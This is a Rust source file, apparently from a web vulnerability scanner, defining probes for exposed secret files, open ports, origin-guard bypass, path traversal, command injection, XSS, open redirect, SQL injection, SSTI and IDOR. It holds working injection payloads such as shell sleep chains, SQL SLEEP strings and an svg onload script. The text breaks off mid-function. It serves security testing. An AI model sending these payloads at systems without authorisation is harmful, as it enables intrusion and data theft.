//! The probes: one attack each, against a running target. Site probes run once; point probes walk every
//! endpoint the crawler found; the phx probes only run when the target is a phx install. Each returns what
//! actually happened, with the request/response proof. A `vulnerable` verdict is a lead to confirm by hand.
use super::*;
use crate::repeater::reflects;

fn mark() -> String {
    uuid::Uuid::new_v4().simple().to_string()[..7].to_string()
}

fn jsonh(origin: &str) -> HashMap<String, String> {
    let mut h = same(origin);
    h.insert("content-type".into(), "application/json".into());
    h
}

/// How a shell would be reached, if the value were not escaped. The sleep marker {s} is filled in.
fn payloads(base: &str, sleep_s: u64) -> Vec<String> {
    ["{b}; sleep {s}", "{b} | sleep {s}", "{b}$(sleep {s})", "{b}`sleep {s}`", "{b}%0asleep {s}", "{b}& sleep {s} &"]
        .iter()
        .map(|t| t.replace("{b}", base).replace("{s}", &sleep_s.to_string()))
        .collect()
}

// ── site-wide probes ──────────────────────────────────────────────────────────────────────────────

fn headers<'a>(send: &'a Sender, origin: &'a str, _o: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let ex = send.send(get("/", origin)).await;
        let r = &ex.res_headers;
        let has = |h: &str| r.contains_key(h);
        let csp = r.get("content-security-policy").map(String::as_str).unwrap_or("");
        let mut missing = vec![];
        if !has("content-security-policy") {
            missing.push("no CSP: nothing limits what scripts a page may load or where it may send data");
        }
        if !has("x-frame-options") && !csp.to_lowercase().contains("frame-ancestors") {
            missing.push("no X-Frame-Options and no CSP frame-ancestors: the page can be framed (clickjacking)");
        }
        if !has("x-content-type-options") {
            missing.push("no X-Content-Type-Options: the browser may sniff a response into another type");
        }
        let banner = r.get("x-powered-by").map(|v| format!("X-Powered-By reveals the stack: {v}.")).unwrap_or_default();
        let mut notes: Vec<String> = missing.iter().map(ToString::to_string).collect();
        if !banner.is_empty() {
            notes.push(banner);
        }
        vec![AttackFinding {
            probe: "security-headers".into(),
            title: "The page is served without some hardening headers".into(),
            severity: if missing.is_empty() { Severity::Info } else { Severity::Low },
            verdict: if notes.is_empty() { Verdict::Blocked } else { Verdict::Vulnerable },
            impact: Impact::Read,
            cwe: cwes(&["CWE-693", "CWE-200"]),
            what: "A page with no CSP, framing or sniffing protection is easier to abuse once an attacker has any foothold in the browser. On a localhost-only app the risk is lower, but these are cheap to add and matter the day phx is exposed.".into(),
            reading: if notes.is_empty() { "The headers checked are all present.".into() } else { notes.join(" ") },
            proof: vec![clean(ex)],
            verified: None,
        }]
    })
}

const EXPOSED: [(&str, &str, &str); 13] = [
    ("/.env", r"(?m)^\s*[A-Z][A-Z0-9_]*\s*=", "an .env file with variables"),
    ("/.env.local", r"(?m)^\s*[A-Z][A-Z0-9_]*\s*=", "an .env.local file"),
    ("/.git/HEAD", r"ref:\s*refs/", "a .git repository (HEAD is readable)"),
    ("/.git/config", r"\[core\]|\[remote ", "the .git config"),
    ("/.svn/entries", r"(?m)^(dir|\d+)\b", "a .svn checkout"),
    ("/.aws/credentials", r"(?i)aws_access_key_id", "AWS credentials"),
    ("/config.json", r#"(?i)["'](password|secret|token|api[_-]?key)["']\s*:"#, "a config.json carrying secrets"),
    ("/.htpasswd", r":\$(apr1|2[aby]|1|6)\$", "an .htpasswd with password hashes"),
    ("/server-status", r"(?i)Apache Server Status|Server Version:", "Apache server-status"),
    ("/actuator/env", r#""(propertySources|activeProfiles)""#, "a Spring Actuator env dump"),
    ("/phpinfo.php", r"(?i)phpinfo\(\)|<title>PHP Version", "a phpinfo() page"),
    ("/swagger.json", r#"(?i)"(swagger|openapi)"\s*:"#, "an API spec (swagger/openapi)"),
    ("/.DS_Store", r"Bud1", "a .DS_Store that lists filenames"),
];

fn sensitive<'a>(send: &'a Sender, base: &'a str, _o: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let mut found = vec![];
        let mut tried = vec![];
        for (path, sig, why) in EXPOSED {
            let ex = send.send(get(path, base)).await;
            let hit = ex.status == 200 && super::re_is_match(sig, &ex.res_body);
            tried.push(ex.clone());
            if hit {
                found.push((why, ex));
            }
        }
        let proof: Vec<Exchange> = if found.is_empty() {
            tried.into_iter().filter(|e| e.status == 200).take(2).map(clean).collect()
        } else {
            found.iter().map(|(_, e)| clean(e.clone())).collect()
        };
        vec![AttackFinding {
            probe: "exposed-files".into(),
            title: if found.is_empty() { "No internal file was reachable".into() } else { format!("Internal files are served over HTTP ({})", found.len()) },
            severity: if found.is_empty() { Severity::Info } else { Severity::High },
            verdict: if found.is_empty() { Verdict::Blocked } else { Verdict::Vulnerable },
            impact: Impact::Read,
            cwe: cwes(&["CWE-200", "CWE-538", "CWE-540"]),
            what: "A web server should never hand out its source control, environment file, backups or status pages. Any of these can leak secrets, credentials or the whole codebase to anyone who knows the path.".into(),
            reading: if found.is_empty() {
                "None of the files checked were served (404 or the body did not match). Only the paths in this list were tried.".into()
            } else {
                format!("Reachable: {}. Open each and rotate anything it exposes.", found.iter().map(|(w, _)| *w).collect::<Vec<_>>().join("; "))
            },
            proof,
            verified: None,
        }]
    })
}

const PORTS: [(u16, &str, bool); 23] = [
    (21, "FTP", false),
    (22, "SSH", false),
    (23, "Telnet", true),
    (25, "SMTP", false),
    (53, "DNS", false),
    (80, "HTTP", false),
    (110, "POP3", false),
    (143, "IMAP", false),
    (443, "HTTPS", false),
    (445, "SMB", true),
    (1433, "MSSQL", true),
    (1521, "Oracle", true),
    (2375, "Docker API", true),
    (3306, "MySQL", true),
    (3389, "RDP", true),
    (5432, "PostgreSQL", true),
    (5900, "VNC", true),
    (6379, "Redis", true),
    (8080, "HTTP-alt", false),
    (8443, "HTTPS-alt", false),
    (9200, "Elasticsearch", true),
    (11211, "Memcached", true),
    (27017, "MongoDB", true),
];

async fn tcp_open(host: &str, port: u16) -> bool {
    tokio::time::timeout(Duration::from_millis(800), tokio::net::TcpStream::connect((host, port)))
        .await
        .map(|r| r.is_ok())
        .unwrap_or(false)
}

fn recon<'a>(_send: &'a Sender, origin: &'a str, _o: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let Ok(u) = Url::parse(origin) else { return vec![] };
        let host = u.host_str().unwrap_or("127.0.0.1").to_string();
        let self_port = u.port().unwrap_or(if u.scheme() == "https" { 443 } else { 80 });
        let mut scan: Vec<(u16, &str, bool)> = PORTS.to_vec();
        if !PORTS.iter().any(|(p, ..)| *p == self_port) {
            scan.push((self_port, "the target app", false));
        }
        let mut open = vec![];
        for (port, service, danger) in scan {
            if tcp_open(&host, port).await {
                open.push((port, service, danger));
            }
        }
        open.sort_by_key(|(p, ..)| *p);
        let loopback = is_loopback(&host);
        let danger: Vec<_> = open.iter().filter(|(.., d)| *d).collect();
        let hit = !loopback && !danger.is_empty();
        let list = open.iter().map(|(p, s, _)| format!("{p} ({s})")).collect::<Vec<_>>().join(", ");
        vec![AttackFinding {
            probe: "open-ports".into(),
            title: if open.is_empty() { "No common port answered".into() } else { format!("{} open port(s): {list}", open.len()) },
            severity: if hit { Severity::High } else { Severity::Info },
            verdict: if hit { Verdict::Vulnerable } else if open.is_empty() { Verdict::Inconclusive } else { Verdict::Blocked },
            impact: Impact::Read,
            cwe: cwes(&["CWE-200"]),
            what: "Every open port is attack surface. Databases, caches, admin panels and the Docker API should never be reachable from the public internet — one open one is frequently the whole compromise.".into(),
            reading: if loopback {
                format!("Open on this machine: {}. These are your own services, expected on loopback; on a public host each would be exposed surface.", if list.is_empty() { "none of the common ports".into() } else { list.clone() })
            } else if hit {
                format!("Reachable from outside: {}. Sensitive services must sit behind the firewall or a VPN, never on the public internet.", danger.iter().map(|(p, s, _)| format!("{s} (:{p})")).collect::<Vec<_>>().join(", "))
            } else {
                format!("Open: {}. Only expected web ports answered.", if list.is_empty() { "none of the common ports".into() } else { list })
            },
            proof: vec![],
            verified: None,
        }]
    })
}

// ── phx-specific probes ───────────────────────────────────────────────────────────────────────────

fn guard<'a>(send: &'a Sender, origin: &'a str, _o: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let route = "/api/conversations";
        let mut legit = same(origin);
        legit.insert("Sec-Fetch-Site".into(), "same-origin".into());
        let legit = send.send(Req { method: "GET".into(), path: route.into(), headers: legit, body: None }).await;
        let attacks: [(&str, HashMap<String, String>); 4] = [
            (
                "cross-site origin",
                HashMap::from([
                    ("Origin".into(), "http://evil.example".into()),
                    ("Sec-Fetch-Site".into(), "cross-site".into()),
                ]),
            ),
            ("spoofed Host (DNS rebinding)", HashMap::from([("Host".into(), "evil.attacker.test".into())])),
            (
                "null origin (sandboxed iframe)",
                HashMap::from([("Origin".into(), "null".into()), ("Sec-Fetch-Site".into(), "cross-site".into())]),
            ),
            ("no browser headers (non-browser client)", HashMap::new()),
        ];
        let mut tried = vec![];
        for (name, headers) in &attacks {
            let ex =
                send.send(Req { method: "GET".into(), path: route.into(), headers: headers.clone(), body: None }).await;
            tried.push((*name, ex));
        }
        let cross: Vec<_> = tried.iter().filter(|(n, _)| *n != "no browser headers (non-browser client)").collect();
        let got: Vec<_> = cross.iter().filter(|(_, e)| e.status == 200).collect();
        let legit_ok = legit.status == 200;
        let vulnerable = legit_ok && !got.is_empty();
        let mut proof = vec![clean(legit.clone())];
        proof.extend(tried.iter().map(|(_, e)| clean(e.clone())));
        vec![AttackFinding {
            probe: "guard-bypass".into(),
            title: "A web page could reach phx's API without a login".into(),
            severity: Severity::Critical,
            verdict: if !legit_ok { Verdict::Inconclusive } else if vulnerable { Verdict::Vulnerable } else { Verdict::Blocked },
            impact: Impact::Read,
            cwe: cwes(&["CWE-346", "CWE-350", "CWE-1385"]),
            what: "phx has no login and runs commands; the only wall is refuse(), which must let in only this computer's own pages. If a cross-site request or a spoofed Host gets 200, any website you open could read your data and drive phx.".into(),
            reading: if !legit_ok {
                format!("The legit request did not get 200 ({}): maybe nothing is running there, or the route moved. Could not judge.", legit.status)
            } else if vulnerable {
                format!("Got in with: {}. The guard let a cross-origin request through — treat as a real hole and confirm by hand.", got.iter().map(|(n, _)| *n).collect::<Vec<_>>().join(", "))
            } else {
                format!("Every bypass was refused ({}). The guard held this time. Not a guarantee for every route or method.", cross.iter().map(|(n, e)| format!("{n}: {}", if e.status != 0 { e.status.to_string() } else { e.error.clone().unwrap_or_default() })).collect::<Vec<_>>().join("; "))
            },
            proof,
            verified: None,
        }]
    })
}

fn confine<'a>(send: &'a Sender, origin: &'a str, _o: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let outside = ["/etc", "/root", "/", "/home"];
        let mut tried = vec![];
        for p in outside {
            let ex = send.send(get(format!("/api/architecture?cwd={}", urlencode(p)), origin)).await;
            tried.push(ex);
        }
        let leaked: Vec<&Exchange> = tried
            .iter()
            .filter(|e| e.status == 200 && super::re_is_match(r#""dir"\s*:\s*"/(etc|root|home)?""#, &e.res_body))
            .collect();
        vec![AttackFinding {
            probe: "path-confinement".into(),
            title: "A cwd parameter reaches folders outside the project".into(),
            severity: if leaked.is_empty() { Severity::Info } else { Severity::High },
            verdict: if leaked.is_empty() { Verdict::Blocked } else { Verdict::Vulnerable },
            impact: Impact::Read,
            cwe: cwes(&["CWE-22", "CWE-285"]),
            what: "The project routes should only open folders under the projects area. Accepting an absolute path such as /etc or /root turns the route into a way to test which paths exist and to read files (docs/*.md) from any of them.".into(),
            reading: if leaked.is_empty() {
                "No outside path was accepted. The confinement held for the paths tried.".into()
            } else {
                format!("Accepted: {}. The route confines nothing; confine it to the projects area and refuse anything outside.", leaked.iter().map(|e| e.path.split("cwd=").nth(1).unwrap_or("")).collect::<Vec<_>>().join(", "))
            },
            proof: tried.iter().map(|e| clean(e.clone())).collect(),
            verified: None,
        }]
    })
}

struct Point {
    where_: &'static str,
    base: &'static str,
    build: fn(&str, &str) -> Req,
}

fn phx_points() -> Vec<Point> {
    vec![
        Point {
            where_: "POST /api/security/audit (cwd)",
            base: "/",
            build: |v, o| Req {
                method: "POST".into(),
                path: "/api/security/audit".into(),
                headers: jsonh(o),
                body: Some(format!("{{\"cwd\":{}}}", serde_json::to_string(v).unwrap_or_default())),
            },
        },
        Point {
            where_: "GET /api/architecture (cwd)",
            base: "/",
            build: |v, o| get(format!("/api/architecture?cwd={}", urlencode(v)), o),
        },
        Point {
            where_: "GET /api/phx/files (q)",
            base: "x",
            build: |v, o| get(format!("/api/phx/files?q={}", urlencode(v)), o),
        },
        Point {
            where_: "GET /api/library/search (q)",
            base: "test",
            build: |v, o| get(format!("/api/library/search?q={}", urlencode(v)), o),
        },
        Point {
            where_: "GET /api/conversations (q)",
            base: "test",
            build: |v, o| get(format!("/api/conversations?q={}", urlencode(v)), o),
        },
    ]
}

fn cmdi<'a>(send: &'a Sender, origin: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let sleep_s = opts.sleep_s;
        let need = (sleep_s as f64 * 1000.0 * 0.8) as u128;
        let mut proof = vec![];
        let mut hit: Option<&'static str> = None;
        for pt in phx_points() {
            let b1 = send.send((pt.build)(pt.base, origin)).await;
            let b2 = send.send((pt.build)(pt.base, origin)).await;
            let base_ms = b1.ms.min(b2.ms);
            for payload in payloads(pt.base, sleep_s) {
                let first = send.send((pt.build)(&payload, origin)).await;
                if first.status == 0 || first.ms < base_ms + need {
                    continue;
                }
                let second = send.send((pt.build)(&payload, origin)).await;
                if second.ms >= base_ms + need {
                    hit = Some(pt.where_);
                    proof = vec![b1, first, second];
                    break;
                }
            }
            if hit.is_some() {
                break;
            }
        }
        vec![cmdi_finding(hit, sleep_s, proof)]
    })
}

fn cmdi_finding(hit: Option<&str>, sleep_s: u64, proof: Vec<Exchange>) -> AttackFinding {
    AttackFinding {
        probe: "command-injection".into(),
        title: hit.map_or("No parameter was made to run a command".into(), |w| format!("A parameter runs a shell command on the target ({w})")),
        severity: if hit.is_some() { Severity::Critical } else { Severity::Info },
        verdict: if hit.is_some() { Verdict::Vulnerable } else { Verdict::Blocked },
        impact: Impact::Rce,
        cwe: cwes(&["CWE-77", "CWE-78"]),
        what: "If a value from a request reaches a shell, an attacker who can call the endpoint runs any program on the machine. The payload only asks the target to sleep; a measured delay means the command ran.".into(),
        reading: hit.map_or_else(
            || "No payload delayed any answer. The values tried are passed as arguments, not through a shell, as far as these attacks reach. Not a proof that no command path exists.".into(),
            |w| format!("The payload added about {sleep_s}s to the answer, twice, at {w}. The value reached a command — treat as a real RCE and confirm by replaying with a longer sleep."),
        ),
        proof: proof.into_iter().map(clean).collect(),
        verified: None,
    }
}

// ── parameter probes (walk the surface) ─────────────────────────────────────────────────────────

const XSS_MARK: &str = "phx7z\"><svg/onload=alert(1)>";

fn xss<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let pts = points2(&opts.endpoints);
        if pts.is_empty() {
            return vec![no_points(
                "reflected-xss",
                "Reflected cross-site scripting (XSS)",
                "does a parameter come back unescaped inside the HTML, so a page can run attacker script?",
                Impact::Read,
                &["CWE-79"],
            )];
        }
        let mut raw = None;
        let mut escaped = None;
        for (ep, name) in &pts {
            let ex = send.send(inject(ep, name, XSS_MARK, base)).await;
            let r = reflects(XSS_MARK, &ex.res_body);
            if r.raw && looks_html(&ex) {
                raw.get_or_insert((at(ep, name), ex));
                break;
            } else if r.escaped || r.raw {
                escaped.get_or_insert((at(ep, name), ex));
            }
        }
        let show = raw.clone().or(escaped.clone());
        vec![AttackFinding {
            probe: "reflected-xss".into(),
            title: raw.as_ref().map_or("No parameter reflected the payload unescaped".into(), |(w, _)| format!("A parameter is reflected unescaped into the HTML ({w})")),
            severity: if raw.is_some() { Severity::High } else { Severity::Info },
            verdict: if raw.is_some() { Verdict::Vulnerable } else if escaped.is_some() { Verdict::Blocked } else { Verdict::Inconclusive },
            impact: Impact::Read,
            cwe: cwes(&["CWE-79"]),
            what: "If a value is written into the page without escaping, an attacker sends a victim a link (or a form post) that runs script in their session — stealing cookies, acting as them, defacing the page.".into(),
            reading: match (&raw, &escaped) {
                (Some((w, _)), _) => format!("The payload came back raw inside HTML through {w}. A crafted request runs script in a visitor's browser. Confirm by opening the proof and watching it execute."),
                (None, Some((w, _))) => format!("The payload was reflected but HTML-escaped through {w}, so it did not execute. The escaping held this time."),
                _ => format!("The payload was not reflected by any of the {} parameter(s) tested across the surface. Not a proof there is no XSS elsewhere (stored or DOM-based is not covered here).", pts.len()),
            },
            proof: show.map(|(_, e)| vec![clean(e)]).unwrap_or_default(),
            verified: None,
        }]
    })
}

const REDIRECT_EVIL: &str = "https://phx-attack.example/pwned";

fn redirect<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let mut pts = points2(&opts.endpoints);
        if pts.is_empty() {
            return vec![no_points(
                "open-redirect",
                "Open redirect",
                "will a parameter make the target redirect the browser to any outside URL?",
                Impact::Read,
                &["CWE-601"],
            )];
        }
        let hint = r"(?i)^(next|url|uri|redirect|redirect_uri|redirecturl|return|returnurl|return_to|dest|destination|to|continue|goto|target|callback|forward|out|link)$";
        pts.sort_by_key(|(_, n)| !super::re_is_match(hint, n));
        let mut hit = None;
        let mut any3xx: Option<Exchange> = None;
        for (ep, name) in &pts {
            let ex = send.send(inject(ep, name, REDIRECT_EVIL, base)).await;
            let loc = ex.res_headers.get("location").cloned().unwrap_or_default();
            if (300..400).contains(&ex.status) {
                any3xx.get_or_insert(ex.clone());
                if loc.starts_with(REDIRECT_EVIL)
                    || super::re_is_match(r"(?i)^https?://(www\.)?phx-attack\.example", &loc)
                {
                    hit = Some((at(ep, name), ex, loc));
                    break;
                }
            }
        }
        vec![AttackFinding {
            probe: "open-redirect".into(),
            title: hit.as_ref().map_or("No parameter opened a redirect off-site".into(), |(w, ..)| format!("A parameter redirects the browser to any URL ({w})")),
            severity: if hit.is_some() { Severity::Medium } else { Severity::Info },
            verdict: if hit.is_some() { Verdict::Vulnerable } else { Verdict::Blocked },
            impact: Impact::Read,
            cwe: cwes(&["CWE-601"]),
            what: "A redirect that trusts a parameter lets an attacker craft a link that starts on your domain and lands on theirs — ideal for phishing and for stealing OAuth codes.".into(),
            reading: match (&hit, &any3xx) {
                (Some((w, _, loc)), _) => format!("{w} sent the browser to {loc} (an outside host). An attacker picks the destination. Allow only a known list of paths."),
                (None, Some(_)) => "The target redirected, but kept the destination on its own site — the external URL was not honoured.".into(),
                _ => format!("No parameter produced an off-site redirect across the {} tested.", pts.len()),
            },
            proof: hit.map(|(_, e, _)| vec![clean(e)]).or_else(|| any3xx.map(|e| vec![clean(e)])).unwrap_or_default(),
            verified: None,
        }]
    })
}

const SQL_ERR: &str = r"(?i)(SQL syntax|SQLSTATE\[|ORA-\d{5}|psql:|PG::\w+Error|pg_query|mysql_fetch|mysqli?_|SQLiteException|SQLite3::|unterminated quoted string|syntax error at or near|Microsoft OLE DB|ODBC SQL Server|Unclosed quotation mark|quoted string not properly terminated|You have an error in your SQL)";

fn sqli<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let pts = points2(&opts.endpoints);
        if pts.is_empty() {
            return vec![no_points(
                "sqli-error",
                "SQL injection (database error)",
                "does a quote in a parameter make a database error surface in the response?",
                Impact::Read,
                &["CWE-89"],
            )];
        }
        let mut hit = None;
        for (ep, name) in &pts {
            let v = base_value(ep, name);
            let before = send.send(inject(ep, name, &v, base)).await;
            let after = send.send(inject(ep, name, &format!("{v}'"), base)).await;
            if super::re_is_match(SQL_ERR, &after.res_body) && !super::re_is_match(SQL_ERR, &before.res_body) {
                hit = Some((at(ep, name), before, after));
                break;
            }
        }
        vec![AttackFinding {
            probe: "sqli-error".into(),
            title: hit.as_ref().map_or("No parameter surfaced a database error".into(), |(w, ..)| format!("A quote in a parameter triggers a database error ({w})")),
            severity: if hit.is_some() { Severity::Critical } else { Severity::Info },
            verdict: if hit.is_some() { Verdict::Vulnerable } else { Verdict::Blocked },
            impact: Impact::Read,
            cwe: cwes(&["CWE-89"]),
            what: "If a parameter is pasted into a SQL query, an attacker reads or changes the whole database. A database error appearing when you add a quote is the classic tell that the value reaches the query unescaped.".into(),
            reading: hit.as_ref().map_or_else(
                || format!("No parameter produced a database error on a quote, across the {} tested. This only catches error-based injection; blind injection is covered by its own probe.", pts.len()),
                |(w, ..)| format!("Adding a quote to {w} produced a database error the clean request did not. The value reaches the query. Confirm with a boolean or UNION test on a copy — do not extract from production."),
            ),
            proof: hit.map(|(_, b, a)| vec![clean(b), clean(a)]).unwrap_or_default(),
            verified: None,
        }]
    })
}

fn sqli_blind<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let pts = points2(&opts.endpoints);
        if pts.is_empty() {
            return vec![no_points(
                "sqli-blind",
                "Blind SQL injection (time-based)",
                "does a parameter delay the answer when asked to, proving a query runs even with no error shown?",
                Impact::Read,
                &["CWE-89"],
            )];
        }
        let s = opts.sleep_s;
        let need = (s as f64 * 1000.0 * 0.8) as u128;
        let mut hit = None;
        for (ep, name) in &pts {
            let v = base_value(ep, name);
            let tpl = [
                format!("{v}' AND SLEEP({s})-- -"),
                format!("{v}'||pg_sleep({s})||'"),
                format!("{v}' AND {s}=SLEEP({s})-- -"),
                format!("{v}\");SELECT SLEEP({s})-- -"),
            ];
            let b1 = send.send(inject(ep, name, &v, base)).await;
            let b2 = send.send(inject(ep, name, &v, base)).await;
            let base_ms = b1.ms.min(b2.ms);
            for payload in tpl {
                let first = send.send(inject(ep, name, &payload, base)).await;
                if first.status == 0 || first.ms < base_ms + need {
                    continue;
                }
                let second = send.send(inject(ep, name, &payload, base)).await;
                if second.ms >= base_ms + need {
                    hit = Some((at(ep, name), vec![b1, first, second]));
                    break;
                }
            }
            if hit.is_some() {
                break;
            }
        }
        vec![AttackFinding {
            probe: "sqli-blind".into(),
            title: hit.as_ref().map_or("No parameter showed a timed delay".into(), |(w, _)| format!("A parameter delays the query on command — blind SQL injection ({w})")),
            severity: if hit.is_some() { Severity::Critical } else { Severity::Info },
            verdict: if hit.is_some() { Verdict::Vulnerable } else { Verdict::Blocked },
            impact: Impact::Read,
            cwe: cwes(&["CWE-89"]),
            what: "Blind SQL injection reads the database one yes/no question at a time, with no error ever shown — a sleep that only fires on a true condition is the proof the query is under the attacker's control.".into(),
            reading: hit.as_ref().map_or_else(
                || format!("No parameter delayed the answer across the {} tested. Not a proof there is no blind injection with a different syntax.", pts.len()),
                |(w, _)| format!("{w} added about {s}s to the answer on command, twice. The query runs attacker SQL. Confirm by extracting a single known value on a copy."),
            ),
            proof: hit.map(|(_, p)| p.into_iter().map(clean).collect()).unwrap_or_default(),
            verified: None,
        }]
    })
}

fn ssti<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let pts = points2(&opts.endpoints);
        if pts.is_empty() {
            return vec![no_points(
                "ssti",
                "Server-side template injection (SSTI)",
                "does a parameter get evaluated by a template engine, so {{7*7}} comes back as 49?",
                Impact::Read,
                &["CWE-1336", "CWE-94"],
            )];
        }
        let mut hit = None;
        for (ep, name) in &pts {
            let ex = send.send(inject(ep, name, "phx{{7*7}}phx", base)).await;
            if ex.res_body.contains("phx49phx") {
                hit = Some((at(ep, name), ex));
                break;
            }
        }
        vec![AttackFinding {
            probe: "ssti".into(),
            title: hit.as_ref().map_or("No parameter evaluated a template expression".into(), |(w, _)| format!("A parameter is evaluated by a template engine ({w})")),
            severity: if hit.is_some() { Severity::Critical } else { Severity::Info },
            verdict: if hit.is_some() { Verdict::Vulnerable } else { Verdict::Blocked },
            impact: Impact::Read,
            cwe: cwes(&["CWE-1336", "CWE-94"]),
            what: "When user input lands inside a server-side template that is then rendered, an attacker's expression runs on the server — usually a short step from reading files and running commands.".into(),
            reading: hit.as_ref().map_or_else(
                || format!("No parameter evaluated the expression across the {} tested.", pts.len()),
                |(w, _)| format!("{w} turned {{{{7*7}}}} into 49: the engine evaluated our input. Escalate carefully on a copy — this is typically RCE."),
            ),
            proof: hit.map(|(_, e)| vec![clean(e)]).unwrap_or_default(),
            verified: None,
        }]
    })
}

fn cmdi_param<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        let pts = points2(&opts.endpoints);
        if pts.is_empty() {
            return vec![no_points(
                "command-injection",
                "Command execution through a parameter (timing)",
                "does any parameter reach a shell, so a command runs on the target?",
                Impact::Rce,
                &["CWE-77", "CWE-78"],
            )];
        }
        let s = opts.sleep_s;
        let need = (s as f64 * 1000.0 * 0.8) as u128;
        let mut hit = None;
        for (ep, name) in &pts {
            let v = base_value(ep, name);
            let b1 = send.send(inject(ep, name, &v, base)).await;
            let b2 = send.send(inject(ep, name, &v, base)).await;
            let base_ms = b1.ms.min(b2.ms);
            for payload in payloads(&v, s) {
                let first = send.send(inject(ep, name, &payload, base)).await;
                if first.status == 0 || first.ms < base_ms + need {
                    continue;
                }
                let second = send.send(inject(ep, name, &payload, base)).await;
                if second.ms >= base_ms + need {
                    hit = Some((at(ep, name), vec![b1, first, second]));
                    break;
                }
            }
            if hit.is_some() {
                break;
            }
        }
        let where_ = hit.as_ref().map(|(w, _)| w.clone());
        let mut f = cmdi_finding(where_.as_deref(), s, hit.map(|(_, p)| p).unwrap_or_default());
        if where_.is_none() {
            f.reading = format!(
                "No payload delayed any answer across the {} parameter(s) tested. Not a proof that no command path exists.",
                pts.len()
            );
        }
        vec![f]
    })
}

const ID_NAME: &str = r"(?i)(^|[_-])(id|uid|uuid|user|users|account|acct|order|orders|invoice|doc|docs|file|files|num|no|key|pid|gid|ref|record)s?$";

fn is_id_like(name: &str, value: &str) -> bool {
    super::re_is_match(ID_NAME, name)
        || super::re_is_match(r"^\d+$", value)
        || super::re_is_match(r"(?i)^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-", value)
}

fn same_body(a: &str, b: &str) -> bool {
    if a == b {
        return !a.is_empty();
    }
    if a.len() < 24 {
        return false;
    }
    (a.len() as i64 - b.len() as i64).unsigned_abs() as usize <= (4).max((a.len() as f64 * 0.03) as usize)
        && a.chars().take(200).eq(b.chars().take(200))
}

fn access_nil(reading: &str) -> AttackFinding {
    AttackFinding {
        probe: "broken-access".into(),
        title: "Broken access control: nothing to test".into(),
        severity: Severity::Info,
        verdict: Verdict::Inconclusive,
        impact: Impact::Read,
        cwe: cwes(&["CWE-639", "CWE-284"]),
        what: "Whether one account (or a signed-out visitor) can reach another account's objects.".into(),
        reading: reading.into(),
        proof: vec![],
        verified: None,
    }
}

fn access<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
    Box::pin(async move {
        if opts.identities.is_empty() {
            return vec![access_nil(
                "No logged-in session was given, so access control was not tested. Paste at least one account's session headers (two or more to compare accounts).",
            )];
        }
        let owner = &opts.identities[0];
        let mut others: Vec<Identity> = opts.identities[1..].to_vec();
        others.push(Identity { name: "a signed-out visitor".into(), headers: HashMap::new() });
        let id_points: Vec<(Endpoint, String)> = opts
            .endpoints
            .iter()
            .flat_map(|ep| {
                params(ep).into_iter().filter(|n| is_id_like(n, &base_value(ep, n))).map(move |name| (ep.clone(), name))
            })
            .collect();
        if id_points.is_empty() {
            return vec![access_nil(&format!(
                "No object-id parameter (id, user, order…) was found across the {} endpoint(s), so there was nothing to tamper for IDOR.",
                opts.endpoints.len()
            ))];
        }
        let mut gap: Option<(String, String, Vec<Exchange>)> = None;
        let mut tested = 0;
        for (ep, name) in &id_points {
            let req_a = inject(ep, name, &base_value(ep, name), base);
            let mut headers_a = req_a.headers.clone();
            headers_a.extend(owner.headers.clone());
            let res_a = send.send(Req { headers: headers_a, ..req_a.clone() }).await;
            if res_a.status != 200 || res_a.res_body.is_empty() {
                continue;
            }
            for b in &others {
                tested += 1;
                let mut headers_b = req_a.headers.clone();
                headers_b.extend(b.headers.clone());
                let res_b = send.send(Req { headers: headers_b, ..req_a.clone() }).await;
                if res_b.status == 200 && same_body(&res_a.res_body, &res_b.res_body) {
                    gap = Some((at(ep, name), b.name.clone(), vec![res_a.clone(), res_b]));
                    break;
                }
            }
            if gap.is_some() {
                break;
            }
        }
        vec![AttackFinding {
            probe: "broken-access".into(),
            title: gap.as_ref().map_or("No object leaked across accounts".into(), |(w, who, _)| format!("{who} can read {}'s object ({w})", owner.name)),
            severity: if gap.is_some() { Severity::High } else { Severity::Info },
            verdict: if gap.is_some() { Verdict::Vulnerable } else if tested > 0 { Verdict::Blocked } else { Verdict::Inconclusive },
            impact: Impact::Read,
            cwe: cwes(&["CWE-639", "CWE-284", "CWE-862"]),
            what: "Broken object-level access (IDOR/BOLA): the server returns a record by the id in the request without checking it belongs to the caller. An attacker just changes the id and reads other people's data.".into(),
            reading: match (&gap, tested) {
                (Some((_, who, _)), _) => format!("Asking for {}'s object as {who} returned the same data. The server does not check ownership. Confirm by reading a second id you know is not yours.", owner.name),
                (None, t) if t > 0 => format!("Across the {} id parameter(s) tested, no other identity got back {}'s object. Access held this time.", id_points.len(), owner.name),
                _ => format!("The {} session returned no readable object (non-200 or empty) at the id parameters found, so there was nothing to cross-check.", owner.name),
            },
            proof: gap.map(|(_, _, p)| p.into_iter().map(clean).collect()).unwrap_or_default(),
            verified: None,
        }]
    })
}

fn xss_stored<'a>(send: &'a Sender, base: &'a str, opts: &'a ProbeOpts) -> BoxFuture<'a, Vec<AttackFinding>> {
